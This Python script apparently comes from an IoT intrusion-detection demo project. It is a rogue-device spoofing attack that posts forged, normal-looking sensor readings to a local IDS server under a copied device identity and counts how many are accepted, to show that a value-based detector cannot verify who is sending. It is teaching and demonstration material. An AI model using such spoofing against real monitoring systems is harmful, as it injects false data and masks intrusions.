"""
rogue_device.py - Rogue-device SPOOFING / IMPERSONATION attack.

This is a SEPARATE fake device.  It does NOT run on the ESP32 and does NOT change
any project code.  It joins the same network and POSTs perfectly NORMAL-looking
sensor JSON to the IDS server while pretending to be the real sensor.

The point it proves:
    A value-based detector (the old IsolationForest, and even the temporal model)
    checks WHAT the values are, never WHO sent them.  So an attacker who copies the
    sensor's normal range is accepted as genuine - the endpoint has no auth/identity.

Authorized use only: run this against your own IDS on your own network for the demo.

Run from the repo root (use the venv so the IsolationForest proof works):
    ./.venv/bin/python rogue_device.py            # runs until Ctrl+C
    ./.venv/bin/python rogue_device.py 15         # send 15 forged messages then stop
"""

import sys
import json
import time
import random
import urllib.request
import urllib.error

# --------------------------------------------------------------------------- #
# Config - edit if your IP changes
# --------------------------------------------------------------------------- #
# Rogue runs on the SAME laptop as ids_dl.py, so localhost is the most reliable
# target (survives Wi-Fi/IP changes).  Running from ANOTHER device?  Put the
# laptop's current LAN IP here (ids_dl.py prints it on startup).
SERVER_IP    = "127.0.0.1"                          # laptop running ids_dl.py
SERVER_URL   = f"http://{SERVER_IP}:8080/"
FEEDBACK_URL = f"http://{SERVER_IP}:8080/feedback"
DEVICE_NAME  = "military_compromised"              # copy the real sensor's identity
INTERVAL     = 1.0                                 # seconds between messages (like the ESP)

# --------------------------------------------------------------------------- #
# Optional demo proof: load the OLD model to show it rates our forged data
# "normal".  This is NOT part of the attack (a real attacker wouldn't have it) -
# it is only here so the demo can display the IsolationForest verdict live.
# --------------------------------------------------------------------------- #
IF_CHECK = None
try:
    import warnings
    warnings.filterwarnings("ignore")
    import joblib
    _MODEL = joblib.load("ids_model.pkl")
    _SCALER = joblib.load("scaler.pkl")

    def IF_CHECK(features):
        pred = _MODEL.predict(_SCALER.transform([features]))[0]   # +1 normal / -1 anomaly
        return "NORMAL  (+1)" if pred == 1 else "ANOMALY (-1)"
except Exception:
    IF_CHECK = None                                # run with the venv to enable this


def fake_reading():
    """A perfectly normal-looking reading - attacker just copies the usual range."""
    return {
        "device": DEVICE_NAME,
        "temperature": round(25 + random.uniform(-1, 2), 2),
        "humidity": round(60 + random.uniform(-2, 2), 2),
        "movement": random.randint(0, 1),
        "sound_level": round(40 + random.uniform(-2, 2), 2),
        "battery": round(80 + random.uniform(-1, 1), 2),
        "fuzz": 1,
        "interval": 1000,
        "phase": "normal",                          # pretend everything is fine
    }


def post(reading):
    req = urllib.request.Request(
        SERVER_URL, data=json.dumps(reading).encode(),
        headers={"Content-Type": "application/json"})
    urllib.request.urlopen(req, timeout=3).read()


def read_feedback():
    try:
        return int(urllib.request.urlopen(FEEDBACK_URL, timeout=3).read().decode().strip())
    except (urllib.error.URLError, OSError, ValueError):
        return None


def main():
    max_msgs = None
    if len(sys.argv) > 1:
        try:
            max_msgs = int(sys.argv[1])
        except ValueError:
            pass

    print("=" * 74)
    print("  ROGUE-DEVICE SPOOFING ATTACK")
    print(f"  impersonating '{DEVICE_NAME}'  ->  {SERVER_URL}")
    print("  attacker origin: THIS machine (not the real ESP-32)")
    print("  payload: perfectly NORMAL-looking readings")
    if IF_CHECK is None:
        print("  (tip: run with ./.venv/bin/python to also show the IsolationForest verdict)")
    print("=" * 74)

    injected = detected = 0
    warned = False
    try:
        while max_msgs is None or injected < max_msgs:
            r = fake_reading()
            try:
                post(r)
            except (urllib.error.URLError, OSError):
                if not warned:
                    print(f"[!] can't reach the IDS at {SERVER_URL} - is ids_dl.py running?")
                    warned = True
                time.sleep(INTERVAL)
                continue

            injected += 1
            fb = read_feedback()
            if fb == 1:
                detected += 1
            feats = [r["temperature"], r["humidity"], r["movement"],
                     r["sound_level"], r["battery"], r["fuzz"], r["interval"]]
            ifv = IF_CHECK(feats) if IF_CHECK else "n/a"
            fbtxt = {0: "0 (not detected)", 1: "1 (DETECTED)"}.get(fb, "?")
            verdict = "ACCEPTED as genuine" if fb in (0, None) else "flagged"
            print(f"[{injected:3d}] temp={r['temperature']:5.1f} hum={r['humidity']:5.1f} "
                  f"snd={r['sound_level']:5.1f} bat={r['battery']:5.1f} | "
                  f"IsolationForest: {ifv} | IDS /feedback: {fbtxt}  ->  {verdict}")
            time.sleep(INTERVAL)
    except KeyboardInterrupt:
        pass

    print("\n" + "=" * 74)
    print(f"  injected {injected} forged messages   |   IDS raised the alarm on: {detected}")
    if injected:
        accepted = injected - detected
        print(f"  the IDS accepted {accepted}/{injected} attacker messages as GENUINE "
              f"({accepted / injected * 100:.0f}%).")
    print("  -> the value-based model verifies VALUES, not WHO is sending them.")
    print("=" * 74)


if __name__ == "__main__":
    main()
